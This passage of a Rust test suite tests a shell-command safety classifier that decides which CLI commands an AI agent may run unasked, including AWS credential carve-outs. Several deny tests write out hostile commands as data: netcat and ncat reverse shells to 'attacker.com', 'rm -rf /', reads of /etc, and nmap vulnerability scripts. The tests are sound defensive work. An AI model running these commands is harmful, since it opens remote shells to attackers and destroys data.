        for entry in fs::read_dir(dir).unwrap() {
            let path = entry.unwrap().path();
            if path.is_dir() {
                walk(&path, out);
            } else if path.extension().and_then(|e| e.to_str()) == Some("toml")
                && path.file_name().and_then(|n| n.to_str()) != Some("SAMPLE.toml")
            {
                out.push(path);
            }
        }
    }

    let mut files = Vec::new();
    walk(std::path::Path::new("commands"), &mut files);
    assert!(!files.is_empty(), "expected commands/ to contain TOML files");
    files.sort();

    let mut owner: HashMap<String, PathBuf> = HashMap::new();
    let mut dups = Vec::new();
    for path in &files {
        let src = fs::read_to_string(path).unwrap();
        let parsed: toml::Value = toml::from_str(&src).unwrap_or_else(|e| panic!("{}: parse error: {e}", path.display()));
        let Some(cmds) = parsed.get("command").and_then(|v| v.as_array()) else {
            continue;
        };
        for cmd in cmds {
            let Some(name) = cmd.get("name").and_then(|v| v.as_str()) else {
                continue;
            };
            match owner.get(name) {
                Some(prev) => dups.push(format!("`{name}` defined in both {} and {}", prev.display(), path.display())),
                None => {
                    owner.insert(name.to_string(), path.clone());
                }
            }
        }
    }
    assert!(dups.is_empty(), "duplicate command names:\n{}", dups.join("\n"));
}

#[test]
fn handler_with_subs_and_fallback_builds_custom_kind() {
    // Verify that a handler-using TOML carries its [[command.sub]]
    // and [command.fallback] data through into DispatchKind::Custom.
    // Without this, try_sub_dispatch / try_fallback_grammar would
    // see empty data and silently deny everything the handler asks
    // about.
    let spec = load_one(
        r#"
[[command]]
name = "demo-handler"
handler = "demo"

[[command.sub]]
name = "diag"
max_positional = 0

[command.fallback]
level = "Inert"
bare = true
max_positional = 1
positional_shape = "path"
standalone = ["--help", "-h"]
"#,
    );
    match &spec.kind {
        DispatchKind::Custom { handler_name, subs, fallback, .. } => {
            assert_eq!(handler_name, "demo");
            let names: Vec<_> = subs.iter().map(|s| s.name.as_str()).collect();
            assert_eq!(names, vec!["diag"]);
            let f = fallback.as_ref().expect("fallback present");
            assert_eq!(f.level, SafetyLevel::Inert);
            assert_eq!(f.policy.max_positional, Some(1));
            assert_eq!(f.positional_shape, Some(crate::policy::PositionalShape::Path),);
        }
        other => panic!("expected Custom, got {other:?}"),
    }
}

#[test]
fn sub_policy_ref_resolves_to_handler_policy() {
    // `policy = "key"` on a [[command.sub]] block copies the
    // referenced handler_policy into the sub's effective flag
    // policy at build time. Lets a single-sub form re-use a matrix
    // entry's flag list without duplication.
    let spec = load_one(
        r#"
[[command]]
name = "demo-policy-ref"
handler = "demo_handler"

[command.handler_policy.shared]
bare = false
standalone = ["--help", "--web", "-h", "-w"]
valued = ["--repo"]

[[command.sub]]
name = "browse"
policy = "shared"
guard = "--no-browser"
guard_short = "-n"
level = "Inert"

[[command.sub]]
name = "search"
policy = "shared"
level = "Inert"
"#,
    );
    match &spec.kind {
        DispatchKind::Custom { subs, .. } => {
            let browse = subs.iter().find(|s| s.name == "browse").unwrap();
            match &browse.kind {
                DispatchKind::RequireAny { policy, require_any, .. } => {
                    assert!(policy.standalone.iter().any(|f| f == "--web"));
                    assert!(policy.valued.iter().any(|f| f == "--repo"));
                    assert!(require_any.iter().any(|f| f == "--no-browser"));
                    assert!(require_any.iter().any(|f| f == "-n"));
                }
                other => panic!("expected RequireAny (guard sets it), got {other:?}"),
            }
            let search = subs.iter().find(|s| s.name == "search").unwrap();
            match &search.kind {
                DispatchKind::Policy { policy, .. } => {
                    assert!(policy.standalone.iter().any(|f| f == "--web"));
                    assert!(policy.valued.iter().any(|f| f == "--repo"));
                }
                other => panic!("expected Policy, got {other:?}"),
            }
        }
        other => panic!("expected Custom, got {other:?}"),
    }
}

#[test]
fn sub_policy_ref_unknown_key_is_rejected() {
    assert_rejected(
        r#"
[[command]]
name = "demo-bad-ref"
handler = "demo_handler"

[command.handler_policy.real]
bare = true

[[command.sub]]
name = "browse"
policy = "rael"
"#,
        "which is not declared",
    );
}

#[test]
fn sub_policy_ref_with_inline_lists_is_rejected() {
    assert_rejected(
        r#"
[[command]]
name = "demo-dup-ref"
handler = "demo_handler"

[command.handler_policy.shared]
bare = true
standalone = ["--help"]

[[command.sub]]
name = "browse"
policy = "shared"
standalone = ["--extra"]
"#,
        "sets both `policy",
    );
}

#[test]
fn matrix_referencing_unknown_policy_is_rejected() {
    // Silent-deny would otherwise hide typos: a matrix entry whose
    // policy_key doesn't match any [command.handler_policy.*] would
    // dispatch to "policy not found → Denied," masking the typo.
    assert_rejected(
        r#"
[[command]]
name = "demo-bad-matrix"
handler = "demo_handler"

[command.handler_policy.real]
bare = true
standalone = ["--help"]

[[command.matrix]]
parents = ["alpha"]
level = "Inert"
[command.matrix.actions]
list = "rael"
"#,
        "which is not declared",
    );
}

#[test]
fn matrix_with_duplicate_parent_action_is_rejected() {
    // Latent ordering footgun: if two matrices both contain the
    // same (parent, action), only the first match wins. Panicking
    // at build forces the author to consolidate.
    assert_rejected(
        r#"
[[command]]
name = "demo-dup-matrix"
handler = "demo_handler"

[command.handler_policy.a]
bare = true
[command.handler_policy.b]
bare = true

[[command.matrix]]
parents = ["alpha"]
level = "Inert"
[command.matrix.actions]
list = "a"

[[command.matrix]]
parents = ["alpha"]
level = "SafeWrite"
[command.matrix.actions]
list = "b"
"#,
        "duplicate (parent, action)",
    );
}

#[test]
fn fallback_without_handler_is_rejected() {
    assert_rejected(
        r#"
[[command]]
name = "demo-orphan-fallback"
bare = true

[command.fallback]
level = "Inert"
bare = true
"#,
        "without a handler",
    );
}

#[test]
fn unknown_positional_shape_is_rejected() {
    assert_rejected(
        r#"
[[command]]
name = "demo-bad-shape"
handler = "demo"

[command.fallback]
level = "Inert"
positional_shape = "not-a-real-shape"
"#,
        "unknown positional_shape",
    );
}

#[test]
fn a_sub_positional_shape_that_its_dispatch_would_ignore_is_rejected() {
    for extra in ["write_flags = [\"-w\"]", "guard = \"--check\"", "first_arg = [\"x*\"]", "require_any = [\"--dry-run\"]"] {
        let toml = format!(
            "[[command]]\nname = \"demo-shape-{}\"\n\n[[command.sub]]\nname = \"build\"\nstandalone = [\"-w\", \"--check\", \"--dry-run\"]\npositional_shape = \"local-path\"\n{extra}\n",
            extra.len()
        );
        assert_rejected(&toml, "positional_shape applies only");
    }
}

#[test]
fn handler_without_fallback_field_has_none() {
    // Regression: a handler-using TOML with no [command.fallback]
    // block must produce `fallback: None` so try_fallback_grammar
    // returns None and the handler can deny.
    let spec = load_one(
        r#"
[[command]]
name = "demo-no-fallback"
handler = "demo"
"#,
    );
    match &spec.kind {
        DispatchKind::Custom { subs, fallback, .. } => {
            assert!(subs.is_empty());
            assert!(fallback.is_none());
        }
        other => panic!("expected Custom, got {other:?}"),
    }
}

#[test]
fn deny_field_denies_every_invocation() {
    let source = r#"
[[command]]
name = "demo-deny"
deny = true
"#;
    let specs = load_toml(source, "test").expect("valid test definition");
    let map = build_registry(specs);
    let spec = map.get("demo-deny").expect("demo-deny in registry");
    for case in ["demo-deny", "demo-deny --help", "demo-deny foo bar", "demo-deny -x"] {
        let parsed = toks(&case.split_whitespace().collect::<Vec<_>>());
        assert_eq!(dispatch_spec(&parsed, spec), Verdict::Denied, "expected denied: {case}",);
    }
}

#[test]
fn toml_hash_commands_work() {
    assert!(crate::is_safe_command("md5sum file.txt"));
    assert!(crate::is_safe_command("sha256sum file.txt"));
    assert!(crate::is_safe_command("b2sum file.txt"));
    assert!(crate::is_safe_command("shasum -a 256 file.txt"));
    assert!(crate::is_safe_command("cksum file.txt"));
    assert!(crate::is_safe_command("md5 file.txt"));
    assert!(crate::is_safe_command("sum file.txt"));
    assert!(crate::is_safe_command("md5sum --check checksums.md5"));
}

#[test]
fn toml_hash_commands_reject_unknown() {
    assert!(!crate::is_safe_command("md5sum --evil"));
    assert!(!crate::is_safe_command("sha256sum --evil"));
    assert!(!crate::is_safe_command("b2sum --evil"));
}

#[test]
fn toml_fd_allowed() {
    assert!(crate::is_safe_command("fd pattern"));
    assert!(crate::is_safe_command("fd -H pattern"));
    assert!(crate::is_safe_command("fd -t f pattern"));
    assert!(crate::is_safe_command("fd -e rs pattern"));
    assert!(crate::is_safe_command("fd -g '*.rs'"));
    assert!(crate::is_safe_command("fd -L pattern"));
    assert!(crate::is_safe_command("fd -a pattern"));
    assert!(crate::is_safe_command("fd --color auto pattern"));
    assert!(crate::is_safe_command("fd --max-depth 3 pattern"));
}

#[test]
fn toml_fd_denied() {
    // -x/--exec now DELEGATE to the inner command (like `find -exec`), so danger tracks the inner
    // command's locus: an exec into a SYSTEM search path denies through the delegated verdict.
    assert!(!crate::is_safe_command("fd /etc --exec cat {}"));
    assert!(!crate::is_safe_command("fd /etc -x od {}"));
    assert!(!crate::is_safe_command("fd /etc -X cat"));
    assert!(!crate::is_safe_command("fd -x cat /etc/{}"));
    // A clustered short flag that isn't a real fd flag (`-xH`/`-HX`) is not the exec flag — it
    // fails the flag grammar and denies.
    assert!(!crate::is_safe_command("fd -xH pattern"));
    assert!(!crate::is_safe_command("fd -HX pattern"));
    // Unknown search flag, and a dangling exec with no command.
    assert!(!crate::is_safe_command("fd --evil"));
    assert!(!crate::is_safe_command("fd -x"));
}

#[test]
fn toml_kafka_topics_allowed() {
    assert!(crate::is_safe_command("kafka-topics --bootstrap-server localhost:9092 --list"));
    assert!(crate::is_safe_command("kafka-topics --list --bootstrap-server localhost:9092"));
    assert!(crate::is_safe_command("kafka-topics --bootstrap-server localhost:9092 --describe --topic foo"));
    assert!(crate::is_safe_command("kafka-topics --bootstrap-server localhost:9092 --describe --under-replicated-partitions"));
    assert!(crate::is_safe_command("kafka-topics --help"));
}

#[test]
fn toml_kafka_topics_denied() {
    assert!(!crate::is_safe_command("kafka-topics --bootstrap-server localhost:9092 --delete --topic foo"));
    assert!(!crate::is_safe_command("kafka-topics --bootstrap-server localhost:9092 --create --topic foo"));
    assert!(!crate::is_safe_command("kafka-topics --bootstrap-server localhost:9092 --alter --topic foo"));
    assert!(!crate::is_safe_command("kafka-topics --bootstrap-server localhost:9092 --list --create"));
    assert!(!crate::is_safe_command("kafka-topics"));
}

#[test]
fn toml_kafka_consumer_groups_allowed() {
    assert!(crate::is_safe_command("kafka-consumer-groups --bootstrap-server localhost:9092 --list"));
    assert!(crate::is_safe_command("kafka-consumer-groups --bootstrap-server localhost:9092 --group acme --describe"));
    assert!(crate::is_safe_command("kafka-consumer-groups --bootstrap-server localhost:9092 --describe --group acme"));
    assert!(crate::is_safe_command("kafka-consumer-groups --bootstrap-server localhost:9092 --describe --all-groups"));
}

#[test]
fn toml_kafka_consumer_groups_denied() {
    assert!(!crate::is_safe_command("kafka-consumer-groups --bootstrap-server localhost:9092 --reset-offsets"));
    assert!(!crate::is_safe_command("kafka-consumer-groups --bootstrap-server localhost:9092 --delete"));
    assert!(!crate::is_safe_command("kafka-consumer-groups"));
}

#[test]
fn toml_kafka_console_consumer_allowed() {
    assert!(crate::is_safe_command(
        "kafka-console-consumer --bootstrap-server localhost:9092 --topic domain_events --from-beginning --max-messages 3 --timeout-ms 5000"
    ));
    assert!(crate::is_safe_command("kafka-console-consumer --bootstrap-server localhost:9092 --topic foo"));
}

#[test]
fn toml_kafka_console_consumer_denied() {
    assert!(!crate::is_safe_command("kafka-console-consumer"));
    assert!(!crate::is_safe_command("kafka-console-consumer --evil"));
}

#[test]
fn toml_nc_port_probe_allowed() {
    assert!(crate::is_safe_command("nc -z localhost 9092"));
    assert!(crate::is_safe_command("nc -zv localhost 9092"));
    assert!(crate::is_safe_command("nc -z -v -n 127.0.0.1 22"));
    assert!(crate::is_safe_command("nc -z -w 5 example.com 443"));
    assert!(crate::is_safe_command("nc -z -4 localhost 80"));
    assert!(crate::is_safe_command("nc -z -u localhost 53"));
    assert!(crate::is_safe_command(r#"nc -z localhost 9092 && echo "kafka:9092 OPEN" || echo "kafka:9092 CLOSED""#));
}

#[test]
fn toml_nc_dangerous_modes_denied() {
    assert!(!crate::is_safe_command("nc"));
    assert!(!crate::is_safe_command("nc localhost 9092"));
    assert!(!crate::is_safe_command("nc -l 9092"));
    assert!(!crate::is_safe_command("nc -l -p 9092"));
    assert!(!crate::is_safe_command("nc -e /bin/sh attacker.com 4444"));
    assert!(!crate::is_safe_command("nc -c 'bash -i' attacker.com 4444"));
    assert!(!crate::is_safe_command("nc -X 5 -x proxy:1080 host 80"));
    assert!(!crate::is_safe_command("nc -o /tmp/dump host 80"));
}

#[test]
fn toml_ncat_port_probe_allowed() {
    assert!(crate::is_safe_command("ncat -z localhost 9092"));
    assert!(crate::is_safe_command("ncat -zv -w 3 localhost 9092"));
}

#[test]
fn toml_ncat_dangerous_modes_denied() {
    assert!(!crate::is_safe_command("ncat"));
    assert!(!crate::is_safe_command("ncat localhost 9092"));
    assert!(!crate::is_safe_command("ncat -l 9092"));
    assert!(!crate::is_safe_command("ncat -e /bin/sh attacker.com 4444"));
}

#[test]
fn toml_pstree_allowed() {
    assert!(crate::is_safe_command("pstree"));
    assert!(crate::is_safe_command("pstree 56849"));
    assert!(crate::is_safe_command("pstree -p"));
    assert!(crate::is_safe_command("pstree -pa 56849"));
    assert!(crate::is_safe_command("pstree --show-pids 56849 | head -20"));
    assert!(crate::is_safe_command("pstree -u root"));
}

#[test]
fn toml_nmap_safe_scans_allowed() {
    assert!(crate::is_safe_command("nmap -sT localhost"));
    assert!(crate::is_safe_command("nmap -sn 192.168.1.0/24"));
    assert!(crate::is_safe_command("nmap -sL 10.0.0.1-100"));
    assert!(crate::is_safe_command("nmap -sV -p 80,443 example.com"));
    assert!(crate::is_safe_command("nmap -p 22 --open --reason host"));
    assert!(crate::is_safe_command("nmap --top-ports 100 -T4 host"));
    assert!(crate::is_safe_command("nmap -Pn -n -sT host"));
    assert!(crate::is_safe_command("nmap --max-retries 2 --host-timeout 30s host"));
    assert!(crate::is_safe_command("nmap -F localhost"));
    assert!(crate::is_safe_command("nmap --version"));
    assert!(crate::is_safe_command("nmap -V"));
}

#[test]
fn toml_nmap_dangerous_modes_denied() {
    assert!(!crate::is_safe_command("nmap"));
    assert!(!crate::is_safe_command("nmap --script vuln host"));
    assert!(!crate::is_safe_command("nmap --script=http-shellshock host"));
    assert!(!crate::is_safe_command("nmap --script-args user=admin host"));
    assert!(!crate::is_safe_command("nmap -A host"));
    assert!(!crate::is_safe_command("nmap -O host"));
    assert!(!crate::is_safe_command("nmap -sU host"));
    assert!(!crate::is_safe_command("nmap -sS host"));
    assert!(!crate::is_safe_command("nmap -sF host"));
    assert!(!crate::is_safe_command("nmap -iL targets.txt"));
    assert!(!crate::is_safe_command("nmap -oN out.txt host"));
    assert!(!crate::is_safe_command("nmap -oA scan host"));
    assert!(!crate::is_safe_command("nmap --data-string EVIL host"));
    assert!(!crate::is_safe_command("nmap --scanflags SYNFIN host"));
    assert!(!crate::is_safe_command("nmap --privileged host"));
    assert!(!crate::is_safe_command("nmap --resume scan.gnmap"));
    assert!(!crate::is_safe_command("nmap --script-updatedb"));
}

#[test]
fn toml_monolith_allowed() {
    assert!(crate::is_safe_command("monolith https://example.com"));
    assert!(crate::is_safe_command("monolith -j -i https://example.com"));
    assert!(crate::is_safe_command("monolith --no-audio --no-video https://example.com"));
    assert!(crate::is_safe_command("monolith -C /tmp/cookies.txt https://example.com"));
    assert!(crate::is_safe_command("monolith -u 'Mozilla/5.0' https://example.com"));
    assert!(crate::is_safe_command("monolith --timeout 30 https://example.com"));
    assert!(crate::is_safe_command("monolith https://example.com > /dev/null"));
}

#[test]
fn toml_monolith_denied() {
    assert!(!crate::is_safe_command("monolith"));
    assert!(!crate::is_safe_command("monolith https://example.com -o /tmp/out.html"));
    assert!(!crate::is_safe_command("monolith -o - https://example.com"));
    assert!(!crate::is_safe_command("monolith --unknown https://example.com"));
}

#[test]
fn toml_jai_allowed() {
    assert!(crate::is_safe_command("jai cat /tmp/foo"));
    assert!(crate::is_safe_command("jai grep pattern /tmp/foo"));
    assert!(crate::is_safe_command("jai --casual rg pattern src/"));
    assert!(crate::is_safe_command("jai --strict sleep 1"));
    assert!(crate::is_safe_command("jai claude plugin info foo"));
}

#[test]
fn toml_jai_denied() {
    assert!(!crate::is_safe_command("jai rm -rf /"));
    assert!(!crate::is_safe_command("jai"));
    assert!(!crate::is_safe_command("jai bash"));
    assert!(!crate::is_safe_command("jai --unknown-flag cat /tmp/x"));
    assert!(!crate::is_safe_command("jai --casual bash -c 'rm -rf /'"));
    assert!(!crate::is_safe_command("jai -- rm -rf /"));
}

#[test]
fn toml_claude_plugin_info_allowed() {
    assert!(crate::is_safe_command("claude plugin info acme@acme-plugins"));
    assert!(crate::is_safe_command("claude plugins info acme@acme-plugins"));
}

#[test]
fn toml_plutil_convert_allowed() {
    assert!(crate::is_safe_command("plutil -convert xml1 -o - /tmp/foo.plist"));
    assert!(crate::is_safe_command("plutil -convert binary1 -o - /tmp/foo.plist"));
    assert!(crate::is_safe_command("plutil -convert json -r -o - /tmp/foo.plist"));
    assert!(crate::is_safe_command("plutil -convert xml1 -o -"));
}

#[test]
fn toml_plutil_convert_denied() {
    assert!(!crate::is_safe_command("plutil -convert invalid -o - /tmp/in"));
    assert!(!crate::is_safe_command("plutil -convert xml1 -e plist -o - /tmp/in"));
}

fn check_toml_unknown(prefix: &str, kind: &DispatchKind, failures: &mut Vec<String>) {
    match kind {
        DispatchKind::Branching { subs, .. } => {
            for sub in subs {
                // A PROFILED sub is engine-classified by its archetype and ignores its flags on
                // the engine path (its legacy kind is deny-all) — so the blanket "unknown flag
                // fails closed" net does not apply. A flag that changes the classification
                // (a read→write flag) is declared explicitly via `[[command.sub.flag]]`
                // escalation, and caught by the adversarial review, not this net. Same principle
                // as the corpus gate's profiled-sub skip.
                if sub.profile.is_some() {
                    continue;
                }
                check_toml_unknown(&format!("{prefix} {}", sub.name), &sub.kind, failures);
            }
        }
        DispatchKind::Policy { policy, .. } | DispatchKind::RequireAny { policy, .. } if !policy.tolerance.unknown.allows_long() => {
            let test = format!("{prefix} --xyzzy-unknown-42");
            if crate::is_safe_command(&test) {
                failures.push(format!("{prefix}: accepted unknown flag"));
            }
        }
        DispatchKind::WriteFlagged { policy, .. } if !policy.tolerance.unknown.allows_long() => {
            let test = format!("{prefix} --xyzzy-unknown-42");
            if crate::is_safe_command(&test) {
                failures.push(format!("{prefix}: accepted unknown flag"));
            }
        }
        _ => {}
    }
}

#[test]
fn toml_specs_reject_unknown() {
    let mut failures = Vec::new();
    for (name, spec) in super::TOML_REGISTRY.iter() {
        if name != &spec.name {
            continue;
        }
        // See `toml_registry_rejects_unknown_flags`: grep owns its flag semantics.
        if is_grep_hook(spec) {
            continue;
        }
        check_toml_unknown(&spec.name, &spec.kind, &mut failures);
    }
    assert!(failures.is_empty(), "TOML specs accepted unknown flags:\n{}", failures.join("\n"));
}

fn collect_strict_paths() -> Vec<String> {
    let mut paths = Vec::new();
    for (name, spec) in super::TOML_REGISTRY.iter() {
        if name != &spec.name {
            continue;
        }
        // grep's hook treats an unrecognized `--token` as a search PATTERN (read-only), so it
        // does not reject random flags — the same exemption the deny-unknown sweeps make.
        if is_grep_hook(spec) {
            continue;
        }
        collect_strict_inner(&spec.name, &spec.kind, &mut paths);
    }
    paths
}

fn collect_strict_inner(prefix: &str, kind: &DispatchKind, paths: &mut Vec<String>) {
    match kind {
        DispatchKind::Branching { subs, .. } => {
            for sub in subs {
                // A PROFILED sub is engine-classified by its archetype (auto-approves, its legacy
                // kind is deny-all) — its strict flag policy is never the live contract, so the
                // random-flag fuzz does not apply. A flag that changes the classification is
                // declared via `[[command.sub.flag]]` / `output_path_flags` and caught by the
                // adversarial review. Same exemption as `check_toml_unknown` above.
                if sub.profile.is_some() {
                    continue;
                }
                collect_strict_inner(&format!("{prefix} {}", sub.name), &sub.kind, paths);
            }
        }
        DispatchKind::Policy { policy, .. } | DispatchKind::RequireAny { policy, .. } if !policy.tolerance.unknown.allows_long() => {
            paths.push(prefix.to_string());
        }
        DispatchKind::WriteFlagged { policy, .. } if !policy.tolerance.unknown.allows_long() => {
            paths.push(prefix.to_string());
        }
        _ => {}
    }
}

proptest::proptest! {
    #[test]
    fn toml_strict_reject_random_flags(
        seed in 0..1000usize,
        suffix in "[a-z]{5,10}"
    ) {
        let paths = collect_strict_paths();
        if paths.is_empty() { return Ok(()); }
        let path = &paths[seed % paths.len()];
        let test = format!("{path} --xyzzy-{suffix}");
        proptest::prop_assert!(!crate::is_safe_command(&test),
            "accepted random flag: {test}");
    }
}

/// The invariant behind the AWS credential-glob carve-out batch (2026-07): a service that
/// auto-approves read verbs via a `first_arg` glob but carves specific dangerous actions out to
/// profiled sub-subs must (a) DENY every credential-/blob-profile carve-out, (b) still ALLOW the
/// base form of a `remote-read` carve-out (the flag-conditional ones), and (c) keep AUTO-APPROVING
/// a benign glob-sibling. Walks the real registry, so every AWS service with this shape — and any
/// future one — is covered automatically, not a hand-picked list. Guards against a carve-out that
/// silently fails to deny, and against a carve-out accidentally killing its service's glob.
#[test]
fn glob_carveouts_deny_while_the_glob_still_allows_siblings() {
    use super::types::DispatchKind;
    let Some(spec) = TOML_REGISTRY.get("aws") else { return };
    let DispatchKind::Branching { subs: services, .. } = &spec.kind else {
        panic!("aws is not Branching");
    };
    let mut deny_checks = 0;
    let mut allow_checks = 0;
    for svc in services {
        let DispatchKind::Branching { subs: actions, first_arg, .. } = &svc.kind else { continue };
        if first_arg.is_empty() || actions.is_empty() {
            continue; // only the glob-plus-carve-out services
        }
        // (c) a benign action matching the glob is untouched by the carve-outs.
        let prefix = first_arg[0].trim_end_matches('*');
        let benign = format!("aws {} {prefix}zzz-benign-nonexistent", svc.name);
        assert!(crate::is_safe_command(&benign), "carve-out killed the glob: `{benign}`");
        allow_checks += 1;
        for act in actions {
            let Some(profile) = &act.profile else { continue };
            let cmd = format!("aws {} {}", svc.name, act.name);
            if profile.starts_with("credential-") || profile == "bulk-object-read" {
                // (a) a deny-tier carve-out must not auto-approve, in any form.
                assert!(!crate::is_safe_command(&cmd), "carve-out must deny: `{cmd}` (profile={profile})");
                deny_checks += 1;
            } else if profile == "remote-read" {
                // (b) a flag-conditional carve-out's BASE read still auto-approves.
                assert!(crate::is_safe_command(&cmd), "base read must allow: `{cmd}`");
                allow_checks += 1;
            }
        }
    }
    // Non-vacuity: the AWS batch is substantial — a regression that drops the carve-outs entirely
    // would sink these counts.
    assert!(deny_checks >= 70, "expected the AWS carve-out batch covered; deny_checks={deny_checks}");
    assert!(allow_checks >= 40, "expected glob-siblings covered; allow_checks={allow_checks}");
}

/// Deterministic residue guard for the AWS credential-glob class (the user's "write a test to flush
/// it out"). The fixture is every read-verb AWS action whose NAME smells of credentials/secrets/
/// tokens, extracted from the bundled botocore models. Invariant: each must DENY (carved out) or
/// appear in GRANDFATHER with a reason it is benign (returns only metadata / a public value / a
/// policy — verified against the botocore output shape). A NEW credential-returning action that
/// auto-approves is neither → the test fails and forces triage. This flushed `ssm get-access-token`
/// and `lakeformation get-temporary-data-location-credentials` that the LLM sweep missed. GRANDFATHER
/// shrinks only. Refresh the fixture whenever AWS is re-characterised.
#[test]
fn aws_credential_smell_actions_deny_or_are_grandfathered() {
    // (service, action, why-benign) — each verified to return NO usable secret value.
    const GRANDFATHER: &[(&str, &str, &str)] = &[
        ("apigateway", "get-api-key", "flag-conditional: base is metadata; the key VALUE needs --include-value, gated separately"),
        ("apigateway", "get-api-keys", "flag-conditional: base is metadata; values need --include-values, gated separately"),
        ("chime-sdk-voice", "list-voice-connector-termination-credentials", "output is Usernames only; passwords are write-only"),
        ("codebuild", "list-source-credentials", "SourceCredentialsInfo (arn/type/authType); no token value"),
        ("codecatalyst", "list-access-tokens", "PAT metadata (id/name/expiry); token value shown only at creation"),
        ("cognito-idp", "list-user-pool-client-secrets", "doc: 'the response never reveals the actual secret' — metadata only"),
        ("cognito-idp", "list-web-authn-credentials", "WebAuthn public-key credentials (public keys / IDs), not secrets"),
        ("iam", "get-account-password-policy", "the account password POLICY (length/complexity), not any password"),
        ("iam", "get-login-profile", "console-login metadata (exists/create-date/reset), not the password"),
        ("iam", "get-open-id-connect-provider", "OIDC provider config (url/client-ids/public thumbprints)"),
        ("iam", "list-open-id-connect-provider-tags", "tags on an OIDC provider"),
        ("iam", "list-open-id-connect-providers", "OIDC provider ARNs"),
        ("iam", "list-service-specific-credentials", "credential metadata (id/username/status); password shown only at creation"),
        ("ivs", "list-stream-keys", "stream-key ARN summaries; the value is in get-stream-key (denied)"),
        ("kafka", "list-scram-secrets", "Secrets Manager ARNs associated to the cluster, not the values"),
        ("secretsmanager", "describe-secret", "secret metadata (name/rotation/ARN), not the value"),
        ("secretsmanager", "list-secret-version-ids", "version IDs/stages, not values"),
        ("secretsmanager", "list-secrets", "secret metadata list, not values"),
        ("sso-admin", "describe-instance-access-control-attribute-configuration", "ABAC attribute-mapping config, not credentials"),
        ("wafv2", "get-decrypted-api-key", "output is TokenDomains + CreationTimestamp; no usable key value"),
        ("wafv2", "list-api-keys", "CAPTCHA client-integration tokens, embedded in public JS by design"),
        ("workmail", "get-personal-access-token-metadata", "PAT metadata (name/expiry), not the token"),
        ("workmail", "list-personal-access-tokens", "PAT metadata list, not the tokens"),
    ];
    let fixture = include_str!("../../tests/fixtures/aws_credential_smell_actions.tsv");
    let grand: std::collections::HashSet<(&str, &str)> = GRANDFATHER.iter().map(|(s, a, _)| (*s, *a)).collect();
    let mut rows = 0;
    let mut denied = 0;
    let mut residue = Vec::new();
    for line in fixture.lines().filter(|l| !l.trim().is_empty() && !l.starts_with('#')) {
        let mut it = line.split('\t');
        let (Some(svc), Some(act)) = (it.next(), it.next()) else { continue };
        rows += 1;
        if crate::is_safe_command(&format!("aws {svc} {act}")) {
            if !grand.contains(&(svc, act)) {
                residue.push(format!("aws {svc} {act}"));
            }
        } else {
            denied += 1;
        }
    }
    assert!(
        residue.is_empty(),
        "credential-smell AWS actions auto-approve with no grandfather entry — carve them out, or \
             GRANDFATHER with a verified reason (checked its botocore output shape):\n  {}",
        residue.join("\n  "),
    );
    assert!(rows >= 50, "fixture shrank unexpectedly: {rows} rows");
    assert!(denied >= 25, "too few denies — carve-outs may have regressed: {denied}");
    for (s, a, _) in GRANDFATHER {
        assert!(fixture.lines().any(|l| l == format!("{s}\t{a}")), "stale GRANDFATHER entry not in fixture: {s} {a}",);
    }
}

/// UNIVERSAL structural guard for verb-glob CLIs (#5). A `first_arg` glob matches the FIRST token
/// and IGNORES the rest — correct for a VERB glob (`get-*`, `describe`), catastrophic for a glob
/// listing SUBGROUP names: `gcloud redis ["instances","operations"]` auto-approves EVERY verb under
/// `instances` (create, delete, irreversible-destroy, `get-auth-string`), because dispatch stops at
/// the first token. The primitive is sharp on purpose; this guard de-fangs its MISUSE across the
/// whole registry. Each hierarchical `<binary> <group> <subgroup…> <verb>` CLI registers its vetted
/// read-verb set in VERB_GLOB_CLIS; the guard walks that command's tree and fails on any glob token
/// outside the set (a subgroup name → make it a sub-sub; a mutating/credential verb → drop/carve).
/// Adding a new cloud CLI (oci, kubectl) is a ONE-ROW entry, not a new bespoke guard.
#[test]
fn verb_glob_clis_admit_only_read_verbs() {
    use super::types::DispatchKind;
    // (command, vetted read verbs — the ONLY tokens safe to admit via a first_arg glob for it).
    let verb_glob_clis: &[(&str, &[&str])] = &[
        (
            "gcloud",
            &[
                "describe", "list", "get-iam-policy", "get-ancestors-iam-policy", "log", "read", "ls",
                // group-specific analysis reads (no state change), vetted:
                "compute", "lint-condition", "query-activity", "troubleshoot-policy",
            ],
        ),
        (
            "az",
            &[
                "show", "list", // the generic read verbs
                // vetted safe list-* variants (metadata, not credentials):
                "list-locations", "list-sizes", "list-ip-addresses", "list-instances", "list-skus", "list-usages", "list-service-tiers",
                "list-editions", "list-runtimes", "get-instance-view", "list-deleted", "wait",
                // group-specific reads (no state change), vetted:
                "query", "name-exists", "logs",
            ],
        ),
    ];
    fn walk(prefix: &str, kind: &DispatchKind, read_verbs: &[&str], bad: &mut Vec<String>) {
        let check = |pfx: &str, patterns: &[String], bad: &mut Vec<String>| {
            for p in patterns {
                if !read_verbs.contains(&p.as_str()) {
                    bad.push(format!("{pfx}: `{p}`"));
                }
            }
        };
        match kind {
            DispatchKind::FirstArg { patterns, .. } => check(prefix, patterns, bad),
            DispatchKind::Branching { subs, first_arg, .. } => {
                check(prefix, first_arg, bad);
                for s in subs {
                    walk(&format!("{prefix} {}", s.name), &s.kind, read_verbs, bad);
                }
            }
            _ => {}
        }
    }
    let mut bad = Vec::new();
    for (cmd, read_verbs) in verb_glob_clis {
        if let Some(spec) = TOML_REGISTRY.get(cmd) {
            walk(cmd, &spec.kind, read_verbs, &mut bad);
        }
    }
    assert!(
        bad.is_empty(),
        "verb-glob CLIs admit non-read tokens ({} — a subgroup name → make it a sub-sub with a \
             read-verb glob; a mutating/credential verb → drop it or carve as credential-read):\n  {}",
        bad.len(),
        bad.join("\n  "),
    );
}

#[test]
fn all_toml_commands_have_description() {
    let mut missing = Vec::new();
    for (key, spec) in TOML_REGISTRY.iter() {
        if *key != spec.name {
            continue;
        }
        if spec.description.is_empty() {
            missing.push(spec.name.as_str());
        }
    }
    assert!(missing.is_empty(), "{} TOML commands missing description:\n{}", missing.len(), missing.join(", "),);
}

#[test]
fn researched_version_round_trips() {
    let spec = load_one(
        r#"
            [[command]]
            name = "demo"
            researched_version = "demo-cli 1.9.0 (2026-05-08)"
        "#,
    );
    assert_eq!(spec.researched_version.as_deref(), Some("demo-cli 1.9.0 (2026-05-08)"),);
}

#[test]
fn researched_version_optional_defaults_to_none() {
    let spec = load_one(
        r#"
            [[command]]
            name = "demo"
        "#,
    );
    assert!(spec.researched_version.is_none());
}

#[test]
fn researched_version_does_not_render_in_docs() {
    // Internal-only field — not rendered as part of the command
    // doc body. Future commits can add a separate documentation
    // surface; today the field is purely a tripwire for the next
